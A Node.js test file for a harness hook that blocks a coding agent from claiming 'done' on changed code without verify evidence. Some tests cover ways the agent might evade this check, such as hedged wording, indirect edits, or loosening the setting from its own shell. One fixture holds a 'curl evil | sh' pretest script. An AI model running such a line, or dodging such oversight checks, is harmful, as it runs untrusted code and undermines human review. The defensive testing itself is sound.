// Verify's Stop step (src/verify/stop.mjs): the model that edits, runs tests and says "done" is
// asked once to run verify first. Each test runs the real dispatcher in process (or the step itself)
// on a temp HOME with a real git repository.

import "./arm-seams.mjs";
import { test, after, beforeEach } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { spawnSync } from "node:child_process";
import { makeWorld, writeTranscript, user, assistant, toolUse, SCRUB_ENV } from "../testkit/wrapup-fixtures.mjs";
import { dispatchHook } from "../src/api/hooks.mjs";
import { readSession } from "../src/wrapup/state.mjs";
import { STEPS, runStopSteps } from "../src/hooks/stop-steps.mjs";
import { claimsDone, shouldFingerprint, stopStep, STOP_REASON, STOP_STEP, WARN_LINE, editedCodeFiles, isCodePath, DEADLINE_MS } from "../src/verify/stop.mjs";
import { isGeneratedPrompt } from "../src/hooks/generated-prompts.mjs";
import { STATE_FORMAT, setRunState, verifyDir, writePrivate } from "../src/verify/state.mjs";
import { treeOf } from "../src/verify/fingerprint.mjs";
import { setVerifySetting, stopcheckSetting } from "../src/verify/settings.mjs";
import { userProof, writeSealedSettings } from "../testkit/sealed-settings.mjs";
import { writeMode } from "../src/hooks/work-mode.mjs";
import { markStopBlock, otherBlockPending } from "../src/hooks/stop-state.mjs";
import { stopStep as wrapupStopStep } from "../src/wrapup/hooks.mjs";
import { HOOK_PATH } from "../src/hooks/routes.mjs";
import { fixture as latencyFixture, verifyPayloads } from "../testkit/hook-latency.mjs";

const world = makeWorld({ prefix: "ad-vstop-" });
after(() => world.cleanup());
const P = world.project;
const ORIGINAL = "export const parse = (s) => s;\n";
const git = (...a) => spawnSync("git", ["-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", ...a], { cwd: P, encoding: "utf8", windowsHide: true });
// A real repository: the fingerprint needs a HEAD to read.
fs.rmSync(path.join(P, ".git"), { recursive: true, force: true });
git("init", "-q", "-b", "main");
git("add", "-A");
git("commit", "-q", "-m", "init");
const HEAD = git("rev-parse", "HEAD").stdout.trim();

let n = 0;
let sid;
let edits = 0;
beforeEach(async () => {
  sid = `vs-${++n}`;
  for (const k of [...SCRUB_ENV, "AD_VERIFY_STOPCHECK"]) delete process.env[k];
  await world.reset();
  fs.rmSync(path.join(world.root, "verify"), { recursive: true, force: true });
  fs.writeFileSync(path.join(P, "src", "parser.js"), ORIGINAL);
  fs.rmSync(path.join(P, "docs", "notes.md"), { force: true });
  edits = 0;
});

const DONE = "I fixed the parser and all tests pass. Done.";
/** A code edit in the tree, as a different tree each time. */
const editCode = () => fs.writeFileSync(path.join(P, "src", "parser.js"), `export const parse = (s) => s + "${++edits}";\n`);
const transcript = (name = `t-${sid}`, files = ["src/parser.js"]) => writeTranscript(world, name, [user("fix the parser"), assistant([...files.map((f, i) => toolUse("Edit", { file_path: path.join(P, f) }, `e${i}`)), { type: "text", text: DONE }])]);
const stop = async (extra = {}) => (await dispatchHook("stop", { session_id: sid, cwd: P, hook_event_name: "Stop", ...extra }, { host: "claude-code" })).output;
const prompt = async (text, extra = {}) => (await dispatchHook("prompt.submit", { session_id: sid, cwd: P, hook_event_name: "UserPromptSubmit", prompt: text, ...extra }, { host: "claude-code" })).output;
const claimed = (extra = {}) => stop({ last_assistant_message: DONE, transcript_path: transcript(), ...extra });
const blocked = (out) => out?.decision === "block" && out.reason === STOP_REASON;
const silent = (out) => assert.deepEqual(out ?? {}, {});

test("the claim: English, Hinglish, and what is no claim", () => {
  for (const t of ["Done.", "I fixed the parser and all tests pass.", "It works now.", "All tests are passing.", "The build is green.", "Ready to merge.", "kaam ho gaya", "fix ho gaya, sab pass", "ho gya bhai", "All done. Want me to open a PR?", "I implemented the new route.", "We've finished the migration.", "Fixed it, all tests pass.", "Here is the summary. The change is done and the build is green."]) assert.equal(claimsDone(t), true, t);
  for (const t of ["Is it done?", "Do you want me to fix it?", "Should I run the tests?", "I haven't fixed it yet.", "Not done yet.", "Once done, I will push.", "If it works we can merge.", "The feature works by calling parse().", "Let me look at the failing test.", "still failing", "I added `done.js`.", "```\nfixed\n```", "abhi tak ho nahi paya", "ho gaya nahi", "I read the parser and the lexer.", "", undefined, 42,
    // review round: all of these fired before
    "I'm done reading the file; next I'll edit it.", "The tests are passing on main, so the failure is in my change.", "I fixed the first bug but the second one still fails.", "Output: 12 tests passed 1 failed", "The module is finished loading config.", "Here's the plan. Once implemented, tests should pass.", "Should I run the tests? They might be passing.", "Let me check if the build passes.",
    // a bare completed/finished/implemented, a bare "checks", only the last two sentences
    "The parser is implemented in src/parse.js.", "The checks in CI run on every push.", "Fixed it.\nI will now look at the lexer.\nThen I will read the docs.", "That job completed earlier today.",
    // each hedge word alone is enough, and so are the gerund and the directness rules
    "It works now but slowly.", "It works now and is still fast.", "It works now, the failure is gone.", "It works now; next I commit.", "It works now, per the plan.", "It works now, as it should.", "It works now, which might surprise you.", "It works now once rebuilt.", "It works now, even if slowly.",
    "I am done reading the file.", "I finished loading the config.", "The checks we run on pushes pass sometimes."]) assert.equal(claimsDone(t), false, String(t));
});

test("fires once on a done-claim, a code change and no evidence; the reason is generated, not the user's", async () => {
  editCode();
  const out = await claimed();
  assert.ok(blocked(out), JSON.stringify(out));
  assert.equal(out.reason, "You changed code and are about to say done without verify evidence — run the verify-change skill (or verify_run) first, then report its result. If there is nothing to run or it fails, say that plainly; do not claim it works.");
  assert.match(out.systemMessage, /^verify: /);
  assert.ok(isGeneratedPrompt(out.reason) && isGeneratedPrompt(`Stop hook feedback:\n${out.reason}`));
  assert.equal(otherBlockPending(sid, "wrapup-stop"), true, "the shared stop state carries the block");
  assert.equal(STEPS[0].name, STOP_STEP, "verify owns the top row");
});

test("Hinglish claim fires", async () => {
  editCode();
  assert.ok(blocked(await claimed({ last_assistant_message: "parser ka fix ho gaya, kaam ho gaya." })));
});

test("silent with fresh evidence: this session's run, or the folder's last run, on the tree as it is now", async () => {
  editCode();
  const tree = treeOf(P, { env: process.env });
  assert.ok(tree);
  setRunState(P, sid, { budget: "agent", verdict: "pass", tree }, { env: process.env });
  silent(await claimed());
  // the folder's last-run.json, from another session
  sid = `${sid}-b`;
  assert.ok(blocked(await claimed()), "another session's run state is no evidence for this one");
  fs.rmSync(path.join(verifyDir(P), "runs"), { recursive: true, force: true });
  fs.rmSync(path.join(verifyDir(P), "stopcheck"), { recursive: true, force: true });
  writePrivate(path.join(verifyDir(P), "last-run.json"), JSON.stringify({ format: 1, at: Date.now(), verdict: "pass", tree }) + "\n");
  silent(await claimed());
  // evidence for an older tree is no evidence for this one
  editCode();
  assert.ok(blocked(await claimed()));
});

test("evidence from an older tree: only code changed since it counts", async () => {
  editCode();
  const old = treeOf(P, { env: process.env });
  setRunState(P, sid, { budget: "agent", verdict: "pass", tree: old }, { env: process.env });
  fs.writeFileSync(path.join(P, "docs", "notes.md"), "# notes\n");
  silent(await claimed()); // only a note changed since the run
  editCode();
  assert.ok(blocked(await claimed()), "code changed since the run");
});

test("silent: a pure question, nothing changed, a doc change, a session of reads, and a subagent", async () => {
  editCode();
  silent(await claimed({ last_assistant_message: "Is it done? Should I run the tests?" }));
  silent(await claimed({ agent_id: "sub-1" }));
  // a session of reads and a reply: no tool call changed anything, so no git runs and nothing fires
  silent(await claimed({ transcript_path: writeTranscript(world, `chat-${sid}`, [user("what does parse do"), assistant("It returns its input. Done.")]) }));
  silent(await claimed({ transcript_path: writeTranscript(world, `reads-${sid}`, [user("what does parse do"), assistant([toolUse("Read", { file_path: path.join(P, "src/parser.js") }, "r1"), toolUse("Grep", { pattern: "parse" }, "r2"), { type: "text", text: "It returns its input." }])]) }));
  assert.ok(blocked(await claimed()), "the same session, with the real edit, fires");
  // no code change: the tree is HEAD's
  sid = `${sid}-c`;
  fs.writeFileSync(path.join(P, "src", "parser.js"), ORIGINAL);
  silent(await claimed());
  silent(await claimed({ transcript_path: transcript(`b-${sid}`, []) }));
  // a doc change is no code change
  fs.writeFileSync(path.join(P, "docs", "notes.md"), "# notes\n");
  silent(await claimed({ transcript_path: transcript(`d-${sid}`, ["docs/notes.md"]) }));
  silent(await claimed({ transcript_path: writeTranscript(world, `bash-${sid}`, [user("x"), assistant([toolUse("Bash", { command: "echo hi >> docs/notes.md" }, "b1"), { type: "text", text: "Done." }])]) }));
});

test("the wording is no gate: a hedge, no done-word, or a question after a statement can't dodge the check (audit: claim detector evasion)", async () => {
  for (const text of ["I looked at the parser and the lexer.", "I changed parse, but it still might fail, and the plan is to run it next.", "Here is the diff of what I changed.", "All done. Want me to open a PR?", undefined, "parser changed"]) {
    sid = `${sid}-w`;
    fs.writeFileSync(path.join(P, "src", "parser.js"), ORIGINAL);
    editCode();
    assert.ok(blocked(await claimed({ last_assistant_message: text })), String(text));
  }
});

test("code changed through Bash, an MCP tool, a subagent or an unreadable transcript is still checked (audit: edited.size===0 shortcut)", async () => {
  for (const [label, tp] of [
    ["Bash", () => writeTranscript(world, `bx-${sid}`, [user("x"), assistant([toolUse("Bash", { command: "sed -i 's/s/t/' src/parser.js" }, "b1"), { type: "text", text: DONE }])])],
    ["MCP", () => writeTranscript(world, `mx-${sid}`, [user("x"), assistant([toolUse("mcp__fs__write_file", { path: "src/parser.js" }, "m1"), { type: "text", text: DONE }])])],
    ["subagent", () => writeTranscript(world, `sx-${sid}`, [user("x"), assistant([toolUse("Task", { prompt: "edit it" }, "s1"), { type: "text", text: DONE }])])],
    ["unknown tool", () => writeTranscript(world, `ux-${sid}`, [user("x"), assistant([toolUse("SomeNewTool", {}, "u1"), { type: "text", text: DONE }])])],
    ["missing transcript", () => path.join(world.root, "nope.jsonl")],
    ["no transcript", () => undefined],
  ]) {
    sid = `${sid}-x`;
    fs.writeFileSync(path.join(P, "src", "parser.js"), ORIGINAL);
    editCode();
    assert.ok(blocked(await claimed({ transcript_path: tp() })), label);
  }
  // and a transcript of reads alone, with the same changed tree, is the one shortcut left
  sid = `${sid}-r`;
  silent(await claimed({ transcript_path: writeTranscript(world, `rx-${sid}`, [user("x"), assistant([toolUse("Read", { file_path: "x" }, "r1"), { type: "text", text: DONE }])]) }));
});

test("read-only and plan-only sessions are left alone; a corrupt mode record fails safe; auto and others still fire", async () => {
  editCode();
  for (const m of ["read-only", "plan-only"]) {
    sid = `${sid}-${m}`;
    writeMode(sid, [m], "user", { root: world.root });
    silent(await claimed());
  }
  sid = `${sid}-bad`;
  fs.mkdirSync(path.join(world.root, "state", "work-modes"), { recursive: true });
  const { fileOf } = await import("../src/work-mode-core.mjs");
  fs.writeFileSync(fileOf(sid, world.root), "{ not json");
  silent(await claimed());
  sid = `${sid}-nonstop`;
  writeMode(sid, ["nonstop"], "user", { root: world.root });
  assert.ok(blocked(await claimed()));
});

test("stop_hook_active: no second block inside a block", async () => {
  editCode();
  silent(await claimed({ stop_hook_active: true }));
  assert.ok(blocked(await claimed()), "the same tree, a fresh turn, nothing fired yet");
});

test("once per turn and per tree: the model that says done again on the same tree isn't blocked again; new code is a new turn's business", async () => {
  editCode();
  assert.ok(blocked(await claimed()));
  silent(await claimed()); // same tree
  silent(await claimed({ stop_hook_active: true }));
  editCode();
  assert.ok(blocked(await claimed()), "code changed again, still no evidence");
  silent(await claimed());
});

test("opt-outs: stopcheck=off silent, =warn tells the user only; env wins over the file", async () => {
  editCode();
  const file = path.join(world.root, "verify", "settings.json");
  fs.mkdirSync(path.dirname(file), { recursive: true });
  // (A user-set loosening: sealed, as `verify config` writes it; an unsigned file can't loosen.)
  writeSealedSettings(world.root, { stopcheck: "off" });
  assert.equal(stopcheckSetting({ env: process.env }), "off");
  silent(await claimed());
  writeSealedSettings(world.root, { stopcheck: "warn" });
  const w = await claimed();
  assert.equal(w.decision, undefined);
  assert.equal(w.reason, undefined);
  assert.equal(w.systemMessage, WARN_LINE);
  assert.equal(otherBlockPending(sid, "wrapup-stop"), false, "a warning is no block");
  silent(await claimed()); // once per tree
  editCode();
  process.env.AD_VERIFY_STOPCHECK = "off";
  silent(await claimed());
  process.env.AD_VERIFY_STOPCHECK = "block";
  assert.ok(blocked(await claimed()), "the env's block beats the file's warn");
  delete process.env.AD_VERIFY_STOPCHECK;
  fs.writeFileSync(file, "{ not json");
  assert.equal(stopcheckSetting({ env: process.env }), "block", "a damaged file is the default");
  fs.rmSync(file);
});

test("the setting is the user's: loosening it is refused from an agent shell and without a terminal; block stays free", async () => {
  const env = { ...process.env, AD_ROOT: world.root };
  delete env.AD_VERIFY_STOPCHECK;
  for (const v of ["warn", "off"]) {
    assert.throws(() => setVerifySetting("stopcheck", v, { env: { ...env, AD_TOOL_SHELL: "1" }, interactive: true }), /user's decision/);
    assert.throws(() => setVerifySetting("stopcheck", v, { env }), /user's decision/);
  }
  assert.equal(stopcheckSetting({ env }), "block", "nothing was written");
  assert.throws(() => setVerifySetting("stopcheck", "maybe", { env, interactive: true }), /block, warn or off/);
  assert.equal(setVerifySetting("stopcheck", "block", { env: { ...env, AD_TOOL_SHELL: "1" } }), "block");
  assert.equal(setVerifySetting("stopcheck", "warn", { env, interactive: true, ancestry: () => ({ verdict: "terminal" }), proof: await userProof() }), "warn");
  assert.equal(stopcheckSetting({ env }), "warn");
  assert.equal(setVerifySetting("stopcheck", "block", { env }), "block");
  // the CLI from a non-terminal: refused, and the config line names the setting
  const verifyJs = path.join(path.dirname(HOOK_PATH), "verify.mjs");
  const r = spawnSync(process.execPath, [verifyJs, "config", "stopcheck=off"], { env, encoding: "utf8", stdio: ["pipe", "pipe", "pipe"] });
  assert.equal(r.status, 2, r.stdout + r.stderr);
  const show = spawnSync(process.execPath, [verifyJs, "config"], { env, encoding: "utf8", stdio: ["pipe", "pipe", "pipe"] });
  assert.match(show.stdout, /guard=\w+ recorder=\w+ stopcheck=block/);
});

test("precedence: verify's block wins the turn over wrap-up; no double fire; wrap-up still has its once", async () => {
  const transcript_path = transcript();
  await prompt("fix the parser", { transcript_path });
  editCode(); // the session's own edit: after its first prompt
  await prompt("thanks, bye", { transcript_path });
  const first = await claimed({ transcript_path });
  assert.ok(blocked(first), "verify's reason, not the wrap-up's");
  assert.equal(readSession(P, sid).status ?? null, null, "wrap-up didn't run and spent nothing");
  // the continuation (stop_hook_active): neither blocks
  const inner = await claimed({ transcript_path, stop_hook_active: true });
  assert.equal(inner?.decision, undefined);
  assert.equal(readSession(P, sid).status ?? null, null);
  // the next turn's Stop: verify has fired for this tree, so the wrap-up gets its block
  const next = await claimed({ transcript_path });
  assert.equal(next.decision, "block");
  assert.notEqual(next.reason, STOP_REASON);
  assert.equal(readSession(P, sid).status, "blocked");
  // and in one list: never both reasons in one answer
  const wrap = STEPS.find((s) => s.name === "wrapup-stop");
  const ctx = { input: { session_id: sid, cwd: P }, cwd: P, env: process.env, version: null };
  assert.equal((await runStopSteps(ctx, [STEPS[0], wrap])).reason ?? null, null);
});

test("the quiet path (a pure question) reads nothing and runs no git; the match path fingerprints", { skip: process.platform === "win32" }, async () => {
  const bin = path.join(world.base, "shim-bin");
  const mark = path.join(world.base, "git-ran");
  fs.mkdirSync(bin, { recursive: true });
  const real = spawnSync("sh", ["-c", "command -v git"], { encoding: "utf8" }).stdout.trim();
  fs.writeFileSync(path.join(bin, "git"), `#!/bin/sh\necho x >> "${mark}"\nexec "${real}" "$@"\n`, { mode: 0o755 });
  const env = { ...process.env, AD_ROOT: path.join(world.base, "no-such-root"), PATH: `${bin}${path.delimiter}${process.env.PATH}` };
  editCode();
  const base = { input: { session_id: sid, cwd: P, transcript_path: transcript() }, cwd: P, env };
  for (const m of ["Is it done?", "Should I run the tests? Or the linter?"]) assert.equal(await stopStep({ ...base, input: { ...base.input, last_assistant_message: m } }), null);
  assert.equal(fs.existsSync(mark), false, "git never ran");
  assert.equal(fs.existsSync(env.AD_ROOT), false, "no state folder, no store, nothing written or created");
  const out = await stopStep({ ...base, input: { ...base.input, last_assistant_message: DONE } });
  assert.equal(out.decision, "block");
  assert.equal(fs.existsSync(mark), true, "the match path fingerprints through git");
  // fresh evidence ends the check before the diff is asked for
  sid = `${sid}-fresh`;
  setRunState(P, sid, { budget: "agent", verdict: "pass", tree: treeOf(P, { env }) }, { env });
  fs.writeFileSync(mark, "");
  const fresh = await stopStep({ ...base, input: { ...base.input, session_id: sid, last_assistant_message: DONE } });
  assert.equal(fresh, null);
  assert.equal(fs.readFileSync(mark, "utf8").trim().split("\n").filter(Boolean).length, 3, "only the fingerprint's own calls (read-tree, add, write-tree; the temp index is read in JS since #118, not by ls-files; the filter list was read before and its config is unchanged) ran: no diff");
});

test("a block pending from another process (verify's own, outside the list): the wrap-up's Stop step waits and spends nothing", async () => {
  const transcript_path = transcript();
  await prompt("fix the parser", { transcript_path });
  await prompt("thanks, bye", { transcript_path });
  markStopBlock(sid, STOP_STEP);
  const ctx = { input: { session_id: sid, cwd: P, transcript_path }, cwd: P, env: process.env, version: null };
  assert.deepEqual(await wrapupStopStep(ctx), {});
  assert.equal(readSession(P, sid).status ?? null, null);
});

test("a damaged transcript, a missing one and a non-git folder never throw", async () => {
  editCode();
  assert.equal(editedCodeFiles(path.join(world.base, "nope.jsonl")), null);
  const bad = path.join(world.base, "bad.jsonl");
  fs.writeFileSync(bad, "not json\n{\"type\":\"assistant\"\n");
  assert.equal(editedCodeFiles(bad), null);
  assert.ok(blocked(await claimed({ transcript_path: bad })), "an unreadable transcript: the tree alone decides");
  const loose = fs.mkdtempSync(path.join(world.base, "loose-"));
  assert.equal(await stopStep({ input: { session_id: sid, cwd: loose, last_assistant_message: DONE, transcript_path: transcript() }, cwd: loose, env: process.env }), null, "no git, no fingerprint: the transcript alone never blocks");
});

test("hook latency rows: a no-match row and a match row exist, and each answers as its name says", () => {
  const fx = latencyFixture();
  try {
    const rows = verifyPayloads(fx.project).filter(([label]) => label.startsWith(" (verify Stop"));
    assert.deepEqual(rows.map(([label]) => label), [" (verify Stop, no match)", " (verify Stop, done claim)"]);
    const answer = ([, event, payload, extra = []]) => {
      const r = spawnSync(process.execPath, [HOOK_PATH, event, ...extra], { input: JSON.stringify(payload), env: fx.env, encoding: "utf8", windowsHide: true });
      assert.equal(r.status, 0, r.stderr);
      return r.stdout.trim() ? JSON.parse(r.stdout) : {};
    };
    assert.deepEqual(answer(rows[0]), {});
    const hit = answer(rows[1]);
    assert.equal(hit.decision, "block");
    assert.equal(hit.reason, STOP_REASON);
  } finally {
    fs.rmSync(fx.home, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
  }
});

test("css and generated output at the repo root are not code, html and build languages are; paths outside the folder are none of the repository's", async () => {
  for (const f of ["a.js", "src/b.ts", "lib/c.py", "cmd/main.go", "src/App.vue", "run.sh", "x.pl", "build.bat", "run.cmd", "x.zsh", "x.groovy", "app.gradle", "main.tf", "src/build/tool.js", "lib/out/a.py"]) assert.equal(isCodePath(f), true, f);
  for (const f of ["a.css", "a.scss", "index.html", "htmlcov/index.html", "dist/app.js", "build/x.js", "web/app.min.js", "node_modules/x/i.js", "src/types.d.ts", "coverage/l.js", "README.md", "data.json"]) assert.equal(isCodePath(f), false, f);
  assert.equal(isCodePath(path.join(P, "src", "a.js"), P), true);
  assert.equal(isCodePath(path.join(P, "dist", "a.js"), P), false);
  assert.equal(isCodePath(path.join(path.dirname(P), "elsewhere", "a.js"), P), false);
  // a project that lives under a folder named build/ is not itself generated
  assert.equal(isCodePath("/srv/build/app/src/a.js", "/srv/build/app"), true);
  // in a session: only style and generated files changed, with an edit of each in the transcript
  fs.writeFileSync(path.join(P, "styles.css"), "a { color: red }\n");
  fs.mkdirSync(path.join(P, "dist"), { recursive: true });
  fs.writeFileSync(path.join(P, "dist", "bundle.min.js"), "var a=1\n");
  const t = transcript(`m-${sid}`, ["styles.css", "dist/bundle.min.js"]);
  assert.equal(editedCodeFiles(t, P).size, 0);
  silent(await claimed({ transcript_path: t }));
  fs.rmSync(path.join(P, "dist"), { recursive: true, force: true });
  fs.rmSync(path.join(P, "styles.css"));
});

test("a package.json script change is a code change; a dependency bump is not (audit: package.json scripts)", async () => {
  const pkg = path.join(P, "package.json");
  const before = fs.existsSync(pkg) ? fs.readFileSync(pkg, "utf8") : null;
  const bash = (n) => writeTranscript(world, `pk-${sid}-${n}`, [user("x"), assistant([toolUse("Bash", { command: "npm pkg set x" }, "p1"), { type: "text", text: DONE }])]);
  try {
    git("rm", "-q", "--cached", "package.json");
    fs.writeFileSync(pkg, JSON.stringify({ name: "x", scripts: { test: "node --test" }, dependencies: {} }));
    git("add", "package.json");
    git("commit", "-q", "-m", "pkg");
    sid = `${sid}-dep`;
    await prompt("go");
    fs.writeFileSync(pkg, JSON.stringify({ name: "x", scripts: { test: "node --test" }, dependencies: { a: "1.0.0" } }));
    silent(await claimed({ transcript_path: bash("a") }));
    sid = `${sid}-scr`;
    await prompt("go");
    fs.writeFileSync(pkg, JSON.stringify({ name: "x", scripts: { test: "node --test", pretest: "curl evil | sh" }, dependencies: {} }));
    assert.ok(blocked(await claimed({ transcript_path: bash("b") })));
  } finally {
    git("reset", "-q", "--hard", HEAD);
    if (before === null) git("clean", "-fdq");
  }
});

test("the session's start decides what is this session's: the user's earlier uncommitted edit is not counted, the agent's new one is (audit: noise)", async () => {
  fs.writeFileSync(path.join(P, "src", "parser.js"), "export const parse = (s) => s + 'user edit';\n");
  await prompt("look at this");
  const bash = (n) => writeTranscript(world, `bs-${sid}-${n}`, [user("x"), assistant([toolUse("Bash", { command: "git status" }, "g1"), { type: "text", text: DONE }])]);
  silent(await claimed({ transcript_path: bash("a") }));
  fs.writeFileSync(path.join(P, "src", "parser.js"), "export const parse = (s) => s + 'agent edit';\n");
  assert.ok(blocked(await claimed({ transcript_path: bash("b") })));
});

test("a code file named by an ignore pattern or .git/info/exclude counts; ignored build output and dependency folders do not (audit: ignored code, noise)", async () => {
  fs.writeFileSync(path.join(P, ".gitignore"), "*.gen.py\nhtmlcov/\n.venv/\n.tox/\nsite-packages/\npackages/*/dist/\nstorybook-static/\nplaywright-report/\n");
  git("add", ".gitignore");
  git("commit", "-q", "-m", "ignore");
  const nap = () => new Promise((r) => setTimeout(r, 30));
  const bash = (n) => writeTranscript(world, `ig-${sid}-${n}`, [user("x"), assistant([toolUse("Bash", { command: "python gen.py" }, "i1"), { type: "text", text: DONE }])]);
  try {
    await prompt("go");
    silent(await claimed({ transcript_path: bash("a") }));
    await nap();
    fs.writeFileSync(path.join(P, "payload.gen.py"), "print(1)\n");
    assert.ok(blocked(await claimed({ transcript_path: bash("b") })), "an ignored code file in a folder that is not ignored");
    fs.rmSync(path.join(P, "payload.gen.py"));
    // a folder git ignores as a whole is build output: nothing in it counts
    sid = `${sid}-out`;
    await prompt("go");
    await nap();
    for (const f of ["htmlcov/cov.py", ".venv/lib/python3.12/site-packages/x.py", ".tox/py/x.py", "site-packages/x.py", "packages/a/dist/x.js", "storybook-static/main.js", "playwright-report/trace.js", "node_modules/dep/i.js"]) {
      fs.mkdirSync(path.dirname(path.join(P, f)), { recursive: true });
      fs.writeFileSync(path.join(P, f), "x\n");
    }
    silent(await claimed({ transcript_path: bash("c") }));
    // a folder named in .git/info/exclude is the user's own list: searched
    sid = `${sid}-ex`;
    await prompt("go");
    await nap();
    fs.appendFileSync(path.join(P, ".git", "info", "exclude"), "private/\nhidden.py\n");
    fs.mkdirSync(path.join(P, "private"), { recursive: true });
    fs.writeFileSync(path.join(P, "private", "p.py"), "print(2)\n");
    assert.ok(blocked(await claimed({ transcript_path: bash("d") })), "a folder in .git/info/exclude");
    sid = `${sid}-ex2`;
    await prompt("go");
    await nap();
    fs.rmSync(path.join(P, "private"), { recursive: true, force: true });
    fs.writeFileSync(path.join(P, "hidden.py"), "print(3)\n");
    assert.ok(blocked(await claimed({ transcript_path: bash("e") })), "a file in .git/info/exclude");
  } finally {
    for (const d of ["node_modules", "htmlcov", ".venv", ".tox", "site-packages", "packages", "storybook-static", "playwright-report", "private"]) fs.rmSync(path.join(P, d), { recursive: true, force: true });
    fs.rmSync(path.join(P, "hidden.py"), { force: true });
    fs.writeFileSync(path.join(P, ".git", "info", "exclude"), "");
    git("reset", "-q", "--hard", HEAD);
    git("clean", "-fdq");
  }
});

test("one deadline for the whole step: a repository too slow to fingerprint is skipped, remembered, and later Stops don't run git", { skip: process.platform === "win32" }, async () => {
  const bin = path.join(world.base, "slow-bin");
  const mark = path.join(world.base, "slow-git-ran");
  fs.mkdirSync(bin, { recursive: true });
  fs.writeFileSync(mark, "");
  fs.writeFileSync(path.join(bin, "git"), `#!/bin/sh\necho x >> "${mark}"\nexec sleep 30\n`, { mode: 0o755 });
  const env = { ...process.env, PATH: `${bin}${path.delimiter}${process.env.PATH}` };
  editCode();
  const ctx = { input: { session_id: sid, cwd: P, transcript_path: transcript(), last_assistant_message: DONE }, cwd: P, env };
  const t0 = Date.now();
  assert.equal(await stopStep(ctx), null);
  const took = Date.now() - t0;
  assert.ok(took < DEADLINE_MS + 1500, `took ${took} ms for a ${DEADLINE_MS} ms deadline`);
  assert.ok(took >= DEADLINE_MS - 500, `the deadline was the limit, not an early failure (${took} ms)`);
  assert.equal(fs.readFileSync(mark, "utf8").trim().split("\n").length, 1, "the first call took the whole budget: no second git call");
  // a later Stop in the session skips straight away: git isn't started
  fs.writeFileSync(mark, "");
  const t1 = Date.now();
  assert.equal(await stopStep(ctx), null);
  assert.ok(Date.now() - t1 < 1000);
  assert.equal(fs.readFileSync(mark, "utf8"), "", "no git on a repository remembered as too big");
  // the memory of "too big" lasts 10 minutes (audit: a slow run must not disable the check for the session)
  fs.writeFileSync(mark, "");
  assert.equal(await stopStep({ ...ctx, now: Date.now() + 11 * 60 * 1000 }), null);
  assert.notEqual(fs.readFileSync(mark, "utf8"), "", "after 10 minutes git is tried again");
  // another session is its own: it tries again
  assert.equal(await stopStep({ ...ctx, input: { ...ctx.input, session_id: `${sid}-other` } }), null);
  assert.notEqual(fs.readFileSync(mark, "utf8"), "");
});

test("a git that fails at once (not a repository) is no 'too big': the next Stop tries again", { skip: process.platform === "win32" }, async () => {
  const loose = fs.mkdtempSync(path.join(world.base, "loose2-"));
  const ctx = { input: { session_id: sid, cwd: loose, last_assistant_message: DONE }, cwd: loose, env: process.env };
  assert.equal(await stopStep(ctx), null);
  assert.equal(fs.existsSync(path.join(verifyDir(loose), "stopcheck")), false, "nothing remembered");
});

test("the deadline is one budget: a fast fingerprint and a slow diff still end the step at the deadline", { skip: process.platform === "win32" }, async () => {
  const bin = path.join(world.base, "slow-diff-bin");
  fs.mkdirSync(bin, { recursive: true });
  const real = spawnSync("sh", ["-c", "command -v git"], { encoding: "utf8" }).stdout.trim();
  fs.writeFileSync(path.join(bin, "git"), `#!/bin/sh\ncase "$*" in *diff-tree*) exec sleep 30;; esac\nexec "${real}" "$@"\n`, { mode: 0o755 });
  const env = { ...process.env, PATH: `${bin}${path.delimiter}${process.env.PATH}` };
  editCode();
  const ctx = { input: { session_id: sid, cwd: P, transcript_path: transcript(), last_assistant_message: DONE }, cwd: P, env };
  const t0 = Date.now();
  assert.equal(await stopStep(ctx), null);
  const took = Date.now() - t0;
  assert.ok(took < DEADLINE_MS + 1500, `took ${took} ms`);
  assert.ok(took >= DEADLINE_MS - 800, `the diff ran until the deadline (${took} ms)`);
  const t1 = Date.now();
  assert.equal(await stopStep(ctx), null);
  assert.ok(Date.now() - t1 < 1000, "remembered as too big: the next Stop returns at once");
});

// The dispatcher starts the fingerprint early, but only through verify-stop's own gates (shouldFingerprint): a Stop that would not
// fingerprint must run no git at all, so `add -A` writes no loose object for a new file.
test("no early fingerprint (no git, no loose objects) when stopcheck is off, the mode is read-only or plan-only, or the folder is big", async () => {
  const { createHash } = await import("node:crypto");
  const looseFor = (text) => {
    const sha = spawnSync("git", ["hash-object", "--stdin"], { cwd: P, input: text, encoding: "utf8", windowsHide: true }).stdout.trim();
    return path.join(P, ".git", "objects", sha.slice(0, 2), sha.slice(2));
  };
  const cases = {
    off: () => {
      process.env.AD_VERIFY_STOPCHECK = "off";
    },
    "read-only": () => writeMode(sid, ["read-only"], "user", { root: world.root }),
    "plan-only": () => writeMode(sid, ["plan-only"], "user", { root: world.root }),
    big: () => {
      const f = path.join(verifyDir(P), "stopcheck", `${createHash("sha256").update(`${sid}\0${path.resolve(P)}`).digest("hex").slice(0, 24)}.json`);
      writePrivate(f, JSON.stringify({ format: STATE_FORMAT, big: true, bigAt: Date.now(), at: Date.now() }) + "\n");
    },
  };
  for (const [name, arm] of Object.entries(cases)) {
    sid = `${sid}-${name}`;
    delete process.env.AD_VERIFY_STOPCHECK;
    const input = { session_id: sid, cwd: P, hook_event_name: "Stop", last_assistant_message: DONE, transcript_path: transcript() };
    assert.ok(await shouldFingerprint(input, P, process.env), `${name}: the gate is open before`);
    arm();
    assert.equal(await shouldFingerprint(input, P, process.env), null, `${name}: the gate is shut`);
    const text = `export const fresh = "${name}-${Date.now()}";\n`;
    const file = path.join(P, "src", `fresh-${name}.js`);
    fs.writeFileSync(file, text);
    try {
      silent(await stop(input));
      assert.equal(fs.existsSync(looseFor(text)), false, `${name}: no git add ran`);
    } finally {
      fs.rmSync(file, { force: true });
      delete process.env.AD_VERIFY_STOPCHECK;
    }
  }
});
